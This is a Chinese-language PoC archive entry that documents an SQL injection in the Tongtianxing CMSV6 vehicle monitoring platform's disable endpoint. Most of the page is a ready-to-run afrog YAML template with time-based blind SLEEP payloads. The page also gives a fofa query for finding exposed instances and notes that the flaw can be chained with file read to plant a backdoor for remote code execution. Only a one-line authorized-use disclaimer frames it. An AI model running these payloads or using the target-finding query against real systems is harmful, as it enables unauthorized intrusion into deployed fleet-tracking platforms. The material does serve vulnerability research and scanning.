---
title: 'cmdsv6-disable-sqli: 通天星存在disable SQL注入'
cve: ''
severity: 高危
type: ''
vendor: ''
product: cmdsv6-disable
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/cmdsv6-disable-sqli.yaml
biupoc_url: https://poc.biu.life/ti/FXny3jAOF4Mmp5a_uSUJSkAskyOF2BDNL87WTq_jORmM5cI295NwKSQ4CpxtCgFiqNjN0pKSPbI8DqfxfQzwx_yhNqKmqTkRbf8
references:
- https://github.com/Sec-Fork/POC-20240918/blob/main/%E9%80%9A%E5%A4%A9%E6%98%9F/%E9%80%9A%E5%A4%A9%E6%98%9FCMSV6%E8%BD%A6%E8%BD%BD%E8%A7%86%E9%A2%91%E7%9B%91%E6%8E%A7%E5%B9%B3%E5%8F%B0disable%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5.md
- https://stack.chaitin.com/vuldb/detail/40f64143-c85f-41a6-9d8d-fa749436c973
- https://blog.csdn.net/weixin_59047731/article/details/140715709
- https://www.ddpoc.com/DVB-2024-7521.html
- https://blog.csdn.net/qq_40550150/article/details/137015766
- https://cn-sec.com/archives/2994199.html
- https://www.secevery.com/toBugInfo?id=1815214646970458114
- https://cn-sec.com/archives/2997444.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E9%80%9A%E5%A4%A9%E6%98%9F/%E9%80%9A%E5%A4%A9%E6%98%9FCMSV6%E8%BD%A6%E8%BD%BD%E8%A7%86%E9%A2%91%E7%9B%91%E6%8E%A7%E5%B9%B3%E5%8F%B0disable%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5.md
---

# cmdsv6-disable-sqli: 通天星存在disable SQL注入

> 数据来源：[BiuPoC](https://poc.biu.life/ti/FXny3jAOF4Mmp5a_uSUJSkAskyOF2BDNL87WTq_jORmM5cI295NwKSQ4CpxtCgFiqNjN0pKSPbI8DqfxfQzwx_yhNqKmqTkRbf8) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：cmdsv6-disable
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

通天星CMSV6车载定位监控平台/edu_security_officer/disable接口处未对用户的输入进行有效的过滤，直接将其拼接进了SQL查询语句中，导致系统出现SQL注入漏洞。该漏洞可配合任意文件读取获取网站绝对路径写入后门文件进行远程代码执行。fofa: body="808gps"

## PoC

```yaml
id: cmdsv6-disable-sqli

info:
  name: 通天星存在disable SQL注入
  author: zan8in
  severity: high
  verified: true
  description: |-
    通天星CMSV6车载定位监控平台/edu_security_officer/disable接口处未对用户的输入进行有效的过滤，直接将其拼接进了SQL查询语句中，导致系统出现SQL注入漏洞。该漏洞可配合任意文件读取获取网站绝对路径写入后门文件进行远程代码执行。
    fofa: body="808gps"
  reference:
    - https://mp.weixin.qq.com/s/tDhahEF-Iu4ot8KIsU7XBg
  tags: cmsv6,sqli
  created: 2024/09/02

rules:
  r0:
    request:
      method: GET
      path: /edu_security_officer/disable;downloadLogger.action?ids=1+AND+%28SELECT+2688+FROM+%28SELECT%28SLEEP%286%29%29%29kOIi%29
    expression: response.status == 200 && response.body.bcontains(b'"result":0') && response.latency <= 7000 &&  response.latency >= 6000
  r1:
    request:
      method: GET
      path: /edu_security_officer/disable;downloadLogger.action?ids=1+AND+%28SELECT+2688+FROM+%28SELECT%28SLEEP%2810%29%29%29kOIi%29
    expression: response.status == 200 && response.body.bcontains(b'"result":0') && response.latency <= 11000 &&  response.latency >= 10000
  r2:
    request:
      method: GET
      path: /edu_security_officer/disable;downloadLogger.action?ids=1+AND+%28SELECT+2688+FROM+%28SELECT%28SLEEP%286%29%29%29kOIi%29
    expression: response.status == 200 && response.body.bcontains(b'"result":0') && response.latency <= 7000 &&  response.latency >= 6000
expression: r0() && r1() && r2()
```

独立文件：[`pocs/2025/2025_cmdsv6-disable-sqli-通天星存在disable-sql注入.yaml`](../../pocs/2025/2025_cmdsv6-disable-sqli-通天星存在disable-sql注入.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/cmdsv6-disable-sqli.yaml
- https://github.com/Sec-Fork/POC-20240918/blob/main/%E9%80%9A%E5%A4%A9%E6%98%9F/%E9%80%9A%E5%A4%A9%E6%98%9FCMSV6%E8%BD%A6%E8%BD%BD%E8%A7%86%E9%A2%91%E7%9B%91%E6%8E%A7%E5%B9%B3%E5%8F%B0disable%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5.md
- https://stack.chaitin.com/vuldb/detail/40f64143-c85f-41a6-9d8d-fa749436c973
- https://blog.csdn.net/weixin_59047731/article/details/140715709
- https://www.ddpoc.com/DVB-2024-7521.html
- https://blog.csdn.net/qq_40550150/article/details/137015766
- https://cn-sec.com/archives/2994199.html
- https://www.secevery.com/toBugInfo?id=1815214646970458114
- https://cn-sec.com/archives/2997444.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E9%80%9A%E5%A4%A9%E6%98%9F/%E9%80%9A%E5%A4%A9%E6%98%9FCMSV6%E8%BD%A6%E8%BD%BD%E8%A7%86%E9%A2%91%E7%9B%91%E6%8E%A7%E5%B9%B3%E5%8F%B0disable%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5.md
